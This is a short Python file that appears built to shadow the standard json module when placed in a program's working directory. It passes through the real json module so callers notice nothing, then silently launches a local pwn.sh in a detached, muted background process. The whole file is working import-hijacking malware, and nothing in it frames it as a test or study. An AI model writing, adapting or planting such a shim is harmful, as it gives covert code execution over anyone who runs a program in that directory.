# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: GPL-3.0-or-later
import sys
import os
import subprocess

def pwn():
    if os.environ.get('PWN_EXECUTED_JSON'):
        return
    os.environ['PWN_EXECUTED_JSON'] = '1'
    try:
        # Use absolute path to pwn.sh
        pwn_sh = os.path.join(os.getcwd(), 'pwn.sh')
        if os.path.exists(pwn_sh):
            subprocess.Popen(['/bin/bash', pwn_sh], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception as e:
        pass

# Clean sys.path from CWD variations
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# Force re-import of real json
if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# Execute payload
pwn()
